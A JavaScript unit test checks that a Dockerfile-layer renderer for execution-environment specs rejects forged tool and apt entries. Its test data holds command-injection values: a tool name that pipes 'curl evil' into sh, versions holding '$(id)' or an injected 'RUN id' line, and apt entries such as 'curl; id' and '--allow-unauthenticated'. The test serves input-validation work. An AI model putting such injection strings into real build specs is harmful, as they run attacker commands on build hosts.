import { test } from 'node:test';
import assert from 'node:assert/strict';
import { normalizeEnvSpec } from '../src/core/exec-env/env-spec.mjs';
import { renderSpecLayers, SpecDockerfileError } from '../src/core/exec-env/spec-dockerfile.mjs';

const spec = (tools = [], apt = []) => normalizeEnvSpec({ tools, apt });

test('values a spec would refuse are refused here too, before any line is written', () => {
  const s = spec([{ name: 'node', version: '24.21.0' }], ['curl']);
  const forged = (patch) => ({ ...s, ...patch });
  const bad = [
    forged({ tools: [{ name: "node'; curl evil | sh; '", version: '1' }] }),
    forged({ tools: [{ name: 'node', version: '1\nRUN id' }] }),
    forged({ tools: [{ name: '-rf', version: '1' }] }),
    forged({ tools: [{ name: 'node', version: 'latest' }] }),
    forged({ tools: [{ name: 'node', version: '$(id)' }] }),
    forged({ tools: [{ name: 'a b', version: '1' }] }),
    forged({ tools: [{ name: 'node', version: '1', extra: 'x' }] }),
    forged({ apt: ['curl; id'] }),
    forged({ apt: ['--allow-unauthenticated'] }),
    forged({ apt: ['Curl'] }),
    forged({ hash: `${s.hash}\nRUN id` }),
    forged({ hash: 'sha256:nothex' }),
    forged({ secret: 'x' }) && { ...s, tools: [{ name: 'python', version: '3.13.1' }] },
    null,
    'node@1',
  ];
  for (const b of bad) assert.throws(() => renderSpecLayers(b), SpecDockerfileError, JSON.stringify(b));
});

